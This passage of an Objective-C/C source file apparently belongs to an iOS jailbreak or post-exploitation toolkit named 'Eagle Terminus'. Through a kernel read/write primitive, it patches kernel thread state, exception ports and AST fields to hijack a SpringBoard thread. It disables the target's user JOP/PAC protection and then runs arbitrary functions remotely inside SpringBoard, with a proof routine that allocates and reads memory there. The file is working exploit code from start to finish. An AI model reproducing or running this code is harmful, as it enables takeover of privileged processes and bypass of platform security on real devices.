    st.__x[0] = dummyPort;
    st.__x[1] = RC_INSTALL_MASK;
    st.__x[2] = exPort;
    st.__x[3] = RC_EXC_BEHAVIOR;
    st.__x[4] = ARM_THREAD_STATE64;
    rc_reply(&bootExc, &st);

    // --- decide whether the syscall thread actually blocked ---------------
    // If the MIG wrapper returns on its own (validation failure or the lock
    // was taken), the thread resumes at RC_FAKE_LR and faults on callMon.
    // A message here means there is no blocked frame to patch.
    usleep(150000);
    rc_exception_message early;
    BOOL earlyFault = callMon && rc_wait_exception(callMon, &early, 400);
    NSLog(@"[rc] install: post-reply fault=%d pc=%#llx lr=%#llx", earlyFault,
          earlyFault ? early.threadState.__pc : 0,
          earlyFault ? early.threadState.__lr : 0);

    // --- redirect the tro local (x27) in the blocked thread's saved state --
    // thread_set_exception_ports_internal keeps tro = get_thread_ro(dummy)
    // in x27 across the blocking lck_mtx_lock; struct arm_kernel_saved_state
    // stores x27 at kstackptr+0x40.  Wait until that slot actually holds the
    // needle: if the syscall thread is still spinning before it parks, the
    // saved state is stale and an early patch would be overwritten.  Only
    // 8-byte reads of the stack are used; a 4 KB bulk read wedges the carrier.
    uint64_t slot = 0;
    BOOL needle = NO;
    for (int i = 0; i < 10 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        if (!slot) slot = rc_find_spilled_tro(ks);
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        NSLog(@"[rc] install: iter %d kstack=%#llx x27=%#llx slot=%#llx "
              "spill=%#llx", i, ks, reg, slot, spilled);
        if (spilled == dummyTro) {
            needle = YES;
        } else if (reg == dummyTro) {
            slot = ks + 0x40;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) {
        patched = rc_patch_slot(slot, dummyTro, targetTro);
        NSLog(@"[rc] install: slot after patch=%#llx", rc64_safe(slot));
    } else {
        NSLog(@"[rc] install: needle not on stack, skipping patch");
    }
    NSLog(@"[rc] install: patched=%d", patched);

    // --- release + kick + verify -------------------------------------------
    uint64_t relQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    relQword = (relQword & 0xffffffff00000000ULL) | RC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        kick = thread_set_exception_ports(dummyPort, 0, exPort,
            RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    } else {
        g_rcSessionUnsafe = 1;
        NSLog(@"[rc] install: release verify failed, skipping kick");
    }
    NSLog(@"[rc] install: release r=%d now=%#llx kick=%#x", rr, relNow, kick);
    if (slot) {
        NSLog(@"[rc] install: slot after kick=%#llx", rc64_safe(slot));
    }

    BOOL installed = NO;
    {
        // One proof read: the kernel stores the actions array pointer at
        // tro+0x30 while installing.  The guard exception that
        // rc_session_start waits for is the real end-to-end proof; keep the
        // transport footprint minimal because model loads are flaky.
        usleep(700000);
        uint64_t actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
        installed = rc_kptr_ok(actionsPtr);
        NSLog(@"[rc] install: actions ptr=%#llx installed=%d", actionsPtr,
              installed);
    }
    return installed;
}

// --- guard injection -------------------------------------------------------

static BOOL rc_inject_guard(uint64_t thread, uint64_t task)
{
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    NSLog(@"[rc] guard: task exc_guard=%#x q=%#llx", guard, q);
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        // Set MP_DELIVER with an atomic unsigned-max qword store: adding a
        // bit only increases the value, so no transient zero is needed and
        // the neighbouring 32-bit field is preserved exactly.
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        int r = krw_kmax64(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        NSLog(@"[rc] guard: exc_guard set-deliver r=%d now=%#x", r, now);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) |
                    ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) |
                    0x4141;
    // Fill the guard info first, then arm the AST last.  ast (0x424) is the
    // high half of the qword at 0x420; adding the bit only increases the
    // value, so an atomic max stores it without touching the field at 0x420.
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    // os_reason (low32) + exception_type (high32).  The H12 max carrier
    // rejects a value whose high plane is zero (the writebuf os_reason write
    // failed with the gate left at OS_REASON_INVALID, so mach_exception_ast
    // silently dropped the guard).  Write both planes nonzero through the
    // max carrier: os_reason=OS_REASON_GUARD, exception_type=EXC_GUARD, the
    // same pair thread_guard_violation uses.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) |
                      (uint64_t)RC_OS_REASON_GUARD;
    int wo = krw_kmax64(thread + RC_THREAD_EXC_OSREASON, osType);
    NSLog(@"[rc] guard: info w=%d/%d/%d reason=%u type=%u code=%#llx sub=%#llx",
          wc, ws, wo, rc32_safe(thread + RC_THREAD_EXC_OSREASON),
          rc32_safe(thread + RC_THREAD_EXC_OSREASON + 4),
          rc64_safe(thread + RC_THREAD_EXC_CODE),
          rc64_safe(thread + RC_THREAD_EXC_SUBCODE));
    // Set AST_MACH_EXCEPTION on the thread and propagate it to the target
    // CPU's pending mask, mirroring ast_propagate (24B156: thread.machine.
    // cpuDatap at thread+0x1b0, cpu_data.cpu_pending_ast at +0x4c,
    // cpu_data.active_thread at +0x30).  Without the CPU kick a userspace-
    // spinning thread never runs ast_taken, so the guard is never delivered.
    // Atomic unsigned-max on the qword below ast / pending_ast: ORing in the
    // high half only ever increases the value, so the carrier stores it
    // without a transient zero of the neighbouring active/ipc_active bits
    // (a forced zero+max there could make exception_deliver drop the guard).
    uint64_t astQ = rc64_safe(thread + RC_THREAD_AST - 4);
    uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
    // Atomic unsigned-max qword OR: the astcarrier test proved this lands a
    // high-half-only change (q=0x6003000000 -> 0x106003000000) without a
    // transient zero and without a read-back that races the target's own
    // AST consumption (the exact/writebuf route fails verification there).
    int r = krw_kmax64(thread + RC_THREAD_AST - 4, astNq);
    BOOL kicked = NO;
    uint64_t cpuData = 0, pendQ = 0, pendNq = 0;
    uint32_t pending = 0, pendingNew = 0;
    for (int i = 0; i < 20 && !kicked; i++) {
        cpuData = rc64_safe(thread + RC_CPU_DATA_P);
        if (rc_kptr_ok(cpuData) &&
            rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) == thread) {
            pendQ = rc64_safe(cpuData + RC_CPU_PENDING_AST - 4);
            pending = (uint32_t)(pendQ >> 32);
            pendingNew = pending | RC_AST_MACH_EXCEPTION;
            pendNq = pendQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
            int pr = krw_kmax64(cpuData + RC_CPU_PENDING_AST - 4, pendNq);
            kicked = (pr == 0);
            break;
        }
        usleep(5000);
    }
    (void)pendingNew;
    // The spinning target can consume the AST (and clear it) between the
    // carrier store and this read-back, so the observed ast is not a success
    // condition.  The exception message on our port is.
    uint32_t ast = rc32_safe(thread + RC_THREAD_AST);
    NSLog(@"[rc] guard: ast=%#x r=%d cpu=%#llx active=%#llx pend=%#x kicked=%d "
          "code=%#llx", ast, r, cpuData,
          rc_kptr_ok(cpuData) ? rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) : 0,
          pending, kicked, code);
    return r == 0;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    rc_thread_state64 original;   // state to restore
    BOOL haveOriginal;
    // The exception whose reply we are holding.  Keeping the fault pending
    // and answering it with the *next* call removes the park round-trip:
    // one reply, one fault and one TH_IN_MACH_EXCEPTION clear per call
    // instead of two.
    rc_exception_message pending;
    BOOL havePending;
    BOOL lastCallSucceeded;
    BOOL lastStopSucceeded;
} rc_session;

static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs)
{
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
        RC_EXCEPTION_MSG_SIZE, port, timeoutMs, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] wait exception kr=%#x (%s)", kr, mach_error_string(kr));
        return NO;
    }
    NSLog(@"[rc] exception type=%u code=%#llx,%#llx pc=%#llx lr=%#llx "
          "sp=%#llx x0=%#llx flags=%#x", exc->exception, exc->codeFirst,
          exc->codeSecond, exc->threadState.__pc, exc->threadState.__lr,
          exc->threadState.__sp, exc->threadState.__x[0],
          exc->threadState.__flags);
    return YES;
}

static BOOL rc_reply(rc_exception_message *exc, rc_thread_state64 *state)
{
    rc_thread_state64 st = *state;
    st.__flags = 0;
    return rc_reply_with_state(exc, &st);
}

// Start a session: install actions, inject the guard, and park the target on
// an unmapped PC so every call begins with a pending BAD_ACCESS.  The task is
// passed in explicitly (proc_task of the owning process) so the guard write
// never depends on the thread_ro layout.
static BOOL rc_session_start(rc_session *s, uint64_t thread, uint64_t tro,
                             uint64_t task)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Platform tasks (SpringBoard) enforce PAC on exception-reply state.
    // Disable user JOP on the target thread first: this is safe to attempt
    // before any exception is armed, and on failure we abort with the target
    // untouched instead of delivering a guard we cannot answer.
    if (!rc_target_disable_user_jop(thread)) {
        NSLog(@"[rc] session: target JOP disable failed; aborting before guard");
        return NO;
    }
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(tro, s->exPort)) return NO;

    uint64_t troTask = rc64_safe(tro + RC_TRO_TASK);
    uint64_t arr = rc64_safe(tro + RC_TRO_EXC_ACTIONS);
    NSLog(@"[rc] session: task=%#llx tro_task@0x28=%#llx actions=%#llx", task,
          troTask, arr);
    if (rc_kptr_ok(arr)) {
        for (int ty = 0; ty < 2; ty++) {
            int t = ty == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
            uint64_t ea = arr + RC_EA_STRIDE * t;
            uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
            NSLog(@"[rc] session: action[%d] port=%#llx flavor=%u behavior=%#x "
                  "priv=%u hard=%u", t, rc_unpac_ptr(portRaw),
                  rc32_safe(ea + RC_EA_FLAVOR), rc32_safe(ea + RC_EA_BEHAVIOR),
                  rc32_safe(ea + 0x10), rc32_safe(ea + 0x14));
        }
    }
    if (!task) return NO;
    if (!rc_inject_guard(thread, task)) return NO;

    rc_exception_message exc;
    // The AST fires on the thread's next return to userspace.
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard: the thread stays blocked in exception_deliver until
    // the first call answers it directly.  This is the same wait as a park,
    // without the extra fault/reply pair (and its exact-zero clear).
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: ready (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// Re-arm the session after a stop(): the exception action installed by
// rc_session_start still points at s->exPort, so only the guard is injected
// again.  This lets a watchdog-monitored main thread return to its run loop
// and check in between batches of remote calls; without it, watchdogd kills
// SpringBoard after 60 seconds without a checkin.
static BOOL rc_session_resume(rc_session *s)
{
    if (!s->exPort || !s->thread || !s->task || s->havePending) return NO;
    if (!rc_inject_guard(s->thread, s->task)) return NO;
    rc_exception_message exc;
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: resume unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: resumed (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
// Core remote call.  data19, when given, overwrites x19..x28 in the reply
// state; setjmp(env) stores exactly those registers at env+0x00..0x47 (the
// x19..x28 slots are stored raw), which is how short argument data (UTF-8
// keys, image names) is planted in the target without any memory-write
// primitive.
static uint64_t rc_session_call_core(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    s->lastCallSucceeded = NO;
    if (!fn || nargs < 0 || nargs > 8 || ndata < 0 || ndata > 10) return 0;
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        s->pending = exc;
        s->havePending = YES;
        return 0;
    }
    if (!rc_reply(&exc, &st)) {
        s->pending = exc;
        s->havePending = YES;
        return 0;
    }

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) return 0;
    s->pending = exc2;
    s->havePending = YES;
    uint64_t ret = exc2.threadState.__x[0];
    BOOL clean = exc2.exception == RC_EXC_BAD_ACCESS_TYPE &&
        ((exc2.threadState.__pc & 0xFFFFFFFFFFULL) == RC_FAKE_LR);
    s->lastCallSucceeded = clean;
    NSLog(@"[rc] call: fn=%#llx ret=%#llx pc=%#llx%s", fn, ret,
          exc2.threadState.__pc, clean ? "" : " (unexpected fault)");
    return ret;
}

static uint64_t rc_session_call(rc_session *s, uint64_t fn, const uint64_t *args,
                                int nargs, int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, NULL, 0, timeoutMs);
}

static uint64_t rc_session_call_data(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, data19, ndata, timeoutMs);
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session *s, int timeoutMs)
{
    s->lastStopSucceeded = NO;
    if (!s->haveOriginal || !s->exPort) return;
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    if (!rc_reply_with_state(&s->pending, &s->original)) return;
    s->havePending = NO;
    s->lastStopSucceeded = YES;
    NSLog(@"[rc] session: restored pc=%#llx flags=%#x", s->original.__pc,
          s->original.__flags);
}

// Eagle's scoped entry point deliberately omits the upstream overlay demo.
// It retains the exact 24B156 target discovery, exception and guard code
// above, and never publishes an Eagle effect capability by itself.
struct EagleTerminusLegacyRemoteSession {
    rc_session native;
    pthread_t owner;
    uint64_t startedMillis;
    bool budgetExpired;
    uint32_t pid;
    bool unsafe;
    uint64_t mallocFunction;
    uint64_t freeFunction;
    uint64_t memsetFunction;
    uint64_t memcpyFunction;
    uint64_t atomicAdd64Function;
};

static pthread_mutex_t g_legacySessionLock = PTHREAD_MUTEX_INITIALIZER;

static uint64_t etrc_monotonic_millis(void) {
    struct timespec now = {0};
    if (clock_gettime(CLOCK_MONOTONIC, &now) != 0 || now.tv_sec < 0 ||
        (uint64_t)now.tv_sec > UINT64_MAX / 1000) return 0;
    return (uint64_t)now.tv_sec * 1000 + (uint64_t)now.tv_nsec / 1000000;
}

static NSString *etrc_system_value(const char *key) {
    char value[256] = {0};
    size_t size = sizeof(value);
    if (sysctlbyname(key, value, &size, NULL, 0) != 0 ||
        size < 2 || size > sizeof(value)) return @"";
    value[sizeof(value) - 1] = '\0';
    return [NSString stringWithUTF8String:value] ?: @"";
}

static bool etrc_exact_legacy_target(void) {
    return EagleTerminusSpringBoardDemoRouteForTarget(
        etrc_system_value("hw.machine"), etrc_system_value("kern.osversion")) ==
        EagleTerminusSpringBoardDemoRouteLegacy24B156;
}

EagleTerminusLegacyRemoteStatus EagleTerminusLegacyRemoteBegin(
    EagleTerminusLegacyRemoteSession **sessionOut) {
    if (!sessionOut) return EagleTerminusLegacyRemoteSessionFailed;
    *sessionOut = NULL;
    if (!etrc_exact_legacy_target()) {
        return EagleTerminusLegacyRemoteUnsupportedTarget;
    }
    if (pthread_mutex_trylock(&g_legacySessionLock) != 0) {
        return EagleTerminusLegacyRemoteBusy;
    }
    if (!eagle_rc_lease_begin_operation()) {
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteBusy;
    }
    const uint64_t mappedIO = KRWCapabilityArbitraryMappedRead |
        KRWCapabilityArbitraryMappedWrite;
    if (!krw_is_ready() ||
        (krw_info().capabilities & mappedIO) != mappedIO) {
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteKernelUnavailable;
    }
    KRWInfo kernel = krw_info();
    if (!kernel.kernelSlide || !kernel.kernelBase) {
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteKernelUnavailable;
    }
    if (g_rcSessionUnsafe) {
        eagle_rc_lease_quarantine();
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteCleanupUncertain;
    }
    rc_compat_init(kernel.kernelSlide);
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc) {
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteSpringBoardUnavailable;
    }
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + koffsetof(proc, pid));
    uint64_t threads[16] = {0};
    int count = rc_task_threads2(task, threads, 16);
    uint64_t thread = count > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    pid_t observedPID = EagleTerminusObservedSpringBoardPID();
    if (!task || !pid || !tro ||
        (observedPID > 0 && (uint32_t)observedPID != pid)) {
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteSpringBoardUnavailable;
    }

    EagleTerminusLegacyRemoteSession *session = calloc(1, sizeof(*session));
    if (!session) {
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteSessionFailed;
    }
    session->owner = pthread_self();
    session->startedMillis = etrc_monotonic_millis();
    session->pid = pid;
    session->mallocFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    session->freeFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "free");
    session->memsetFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    session->memcpyFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcpy");
    session->atomicAdd64Function =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "OSAtomicAdd64");
    uint64_t getpidFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    if (!session->startedMillis || !session->mallocFunction || !session->freeFunction ||
        !session->memsetFunction || !session->memcpyFunction ||
        !session->atomicAdd64Function || !getpidFunction) {
        free(session);
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteSessionFailed;
    }

    if (!rc_session_start(&session->native, thread, tro, task)) {
        // If the original state was captured, attempt to return the target
        // thread before quarantining. A partial installer has no proven
        // retry path, so keep any uncertain exception port alive.
        if (session->native.haveOriginal && session->native.havePending) {
            rc_session_stop(&session->native,
                EagleTerminusLegacyEndTimeoutMillis(
                    session->startedMillis, etrc_monotonic_millis()));
        }
        eagle_rc_lease_quarantine();
        free(session);
        eagle_rc_lease_end_operation();
        pthread_mutex_unlock(&g_legacySessionLock);
        return EagleTerminusLegacyRemoteCleanupUncertain;
    }
    int pidTimeout = EagleTerminusLegacyCallTimeoutMillis(
        session->startedMillis, etrc_monotonic_millis());
    if (!pidTimeout) {
        session->budgetExpired = true;
        NSLog(@"[terminus-remote] call budget expired before PID proof");
        EagleTerminusLegacyRemoteStatus ended = EagleTerminusLegacyRemoteEnd(session);
        return ended == EagleTerminusLegacyRemoteOK
            ? EagleTerminusLegacyRemoteBudgetExpired
            : EagleTerminusLegacyRemoteCleanupUncertain;
    }
    uint64_t remotePID = rc_session_call(&session->native, getpidFunction,
                                         NULL, 0, pidTimeout);
    if (!session->native.lastCallSucceeded || remotePID != pid) {
        session->unsafe = true;
        (void)EagleTerminusLegacyRemoteEnd(session);
        return EagleTerminusLegacyRemoteCleanupUncertain;
    }
    *sessionOut = session;
    return EagleTerminusLegacyRemoteOK;
}

bool EagleTerminusLegacyRemoteCall(EagleTerminusLegacyRemoteSession *session,
    uint64_t function, const uint64_t *arguments, size_t argumentCount,
    uint64_t *result) {
    if (!session || !pthread_equal(session->owner, pthread_self()) ||
        session->unsafe || !function || !result ||
        argumentCount > 8 || (argumentCount && !arguments)) return false;
    pid_t livePID = EagleTerminusObservedSpringBoardPID();
    if (livePID > 0 && (uint32_t)livePID != session->pid) {
        session->unsafe = true;
        return false;
    }
    int timeout = EagleTerminusLegacyCallTimeoutMillis(
        session->startedMillis, etrc_monotonic_millis());
    if (!timeout) {
        session->budgetExpired = true;
        NSLog(@"[terminus-remote] call budget expired; restoring target without another call");
        return false;
    }
    uint64_t value = rc_session_call(&session->native, function, arguments,
                                     (int)argumentCount, timeout);
    if (!session->native.lastCallSucceeded) {
        session->unsafe = true;
        return false;
    }
    *result = value;
    return true;
}

static bool etrc_atomic_call(void *context, uint64_t function,
                             const uint64_t *arguments, size_t argumentCount,
                             uint64_t *result) {
    return EagleTerminusLegacyRemoteCall(context, function, arguments,
                                          argumentCount, result);
}

EagleTerminusAtomicReadStatus EagleTerminusLegacyRemoteRead(
    EagleTerminusLegacyRemoteSession *session, uint64_t address,
    void *destination, size_t length) {
    if (!session || !pthread_equal(session->owner, pthread_self())) {
        return EagleTerminusAtomicReadInvalidArgument;
    }
    EagleTerminusAtomicReadTransport transport = {
        .call = etrc_atomic_call,
        .context = session,
        .mallocFunction = session->mallocFunction,
        .freeFunction = session->freeFunction,
        .memsetFunction = session->memsetFunction,
        .memcpyFunction = session->memcpyFunction,
        .atomicAdd64Function = session->atomicAdd64Function,
    };
    EagleTerminusAtomicReadStatus status = EagleTerminusAtomicRead(
        &transport, address, destination, length);
    if (status == EagleTerminusAtomicReadCleanupUncertain) {
        session->unsafe = true;
    }
    return status;
}

EagleTerminusLegacyRemoteStatus EagleTerminusLegacyRemoteEnd(
    EagleTerminusLegacyRemoteSession *session) {
    if (!session) return EagleTerminusLegacyRemoteSessionFailed;
    if (!pthread_equal(session->owner, pthread_self())) {
        return EagleTerminusLegacyRemoteBusy;
    }
    rc_session_stop(&session->native,
        EagleTerminusLegacyEndTimeoutMillis(
            session->startedMillis, etrc_monotonic_millis()));
    bool clean = session->native.lastStopSucceeded && !session->unsafe &&
        !g_rcSessionUnsafe;
    if (clean && session->native.exPort != MACH_PORT_NULL) {
        clean = mach_port_destruct(mach_task_self(), session->native.exPort,
                                  0, 0) == KERN_SUCCESS;
    }
    if (!clean) eagle_rc_lease_quarantine();
    free(session);
    eagle_rc_lease_end_operation();
    pthread_mutex_unlock(&g_legacySessionLock);
    return clean ? EagleTerminusLegacyRemoteOK :
        EagleTerminusLegacyRemoteCleanupUncertain;
}

EagleTerminusLegacyProofResult EagleTerminusLegacyRemoteRunProof(void) {
    EagleTerminusLegacyProofResult proof = {
        .status = EagleTerminusLegacyRemoteSessionFailed,
        .stage = EagleTerminusLegacyProofBegin,
    };
    EagleTerminusLegacyRemoteSession *session = NULL;
    proof.status = EagleTerminusLegacyRemoteBegin(&session);
    if (proof.status != EagleTerminusLegacyRemoteOK) {
        proof.budgetExpired = proof.status == EagleTerminusLegacyRemoteBudgetExpired;
        return proof;
    }
    proof.springBoardPID = session->pid;

    uint64_t scratch = 0;
    uint64_t value = 0;
    bool allPassed = false;
    uint64_t getpidFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t memcmpFunction = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memcmp");
    proof.stage = EagleTerminusLegacyProofPID;
    if (!getpidFunction || !EagleTerminusLegacyRemoteCall(
            session, getpidFunction, NULL, 0, &value) ||
        value != session->pid) goto done;

    proof.stage = EagleTerminusLegacyProofAllocation;
    if (!EagleTerminusLegacyRemoteCall(
            session, session->mallocFunction, (uint64_t[]){16}, 1, &scratch) ||
        !scratch) goto done;
    if (scratch & 7) {
        session->unsafe = true;
        goto done;
    }
    if (!EagleTerminusLegacyRemoteCall(
            session, session->memsetFunction,
            (uint64_t[]){scratch, 0x5a, 16}, 3, &value) ||
        value != scratch) goto done;
    proof.stage = EagleTerminusLegacyProofZeroReturn;
    if (!memcmpFunction || !EagleTerminusLegacyRemoteCall(
            session, memcmpFunction,
            (uint64_t[]){scratch, scratch, 16}, 3, &value) ||
        value != 0) goto done;
    proof.zeroReturnVerified = true;

    proof.stage = EagleTerminusLegacyProofNonzeroRead;
    uint8_t bytes[16] = {0};
    if (EagleTerminusLegacyRemoteRead(session, scratch, bytes, sizeof(bytes)) !=
        EagleTerminusAtomicReadOK) goto done;
    for (size_t index = 0; index < sizeof(bytes); ++index) {
        if (bytes[index] != 0x5a) goto done;
    }
    proof.nonzeroReadVerified = true;

    proof.stage = EagleTerminusLegacyProofZeroRead;
    if (!EagleTerminusLegacyRemoteCall(
            session, session->memsetFunction,
            (uint64_t[]){scratch, 0, 16}, 3, &value) ||
        value != scratch) goto done;
    if (EagleTerminusLegacyRemoteRead(session, scratch, bytes, sizeof(bytes)) !=
        EagleTerminusAtomicReadOK) goto done;
    for (size_t index = 0; index < sizeof(bytes); ++index) {
        if (bytes[index] != 0) goto done;
    }
    proof.zeroReadVerified = true;

    proof.stage = EagleTerminusLegacyProofFree;
    if (!EagleTerminusLegacyRemoteCall(
            session, session->freeFunction, (uint64_t[]){scratch}, 1, &value)) {
        goto done;
    }
    scratch = 0;
    proof.stage = EagleTerminusLegacyProofEnd;
    allPassed = true;

done:
    // A failed remote dispatch makes the session uncertain. Do not attempt
    // another target call just to free scratch in that state.
    if (scratch && !session->unsafe) {
        if (!EagleTerminusLegacyRemoteCall(
                session, session->freeFunction,
                (uint64_t[]){scratch}, 1, &value)) {
            session->unsafe = true;
        }
    }
    proof.budgetExpired = session->budgetExpired;
    EagleTerminusLegacyRemoteStatus endStatus = EagleTerminusLegacyRemoteEnd(session);
    proof.cleanupConfirmed = endStatus == EagleTerminusLegacyRemoteOK;
    if (!proof.cleanupConfirmed) {
        proof.status = EagleTerminusLegacyRemoteCleanupUncertain;
        proof.stage = EagleTerminusLegacyProofEnd;
    } else if (allPassed) {
        proof.status = EagleTerminusLegacyRemoteOK;
        proof.stage = EagleTerminusLegacyProofComplete;
    } else {
        proof.status = EagleTerminusLegacyRemoteCallFailed;
    }
    return proof;
}
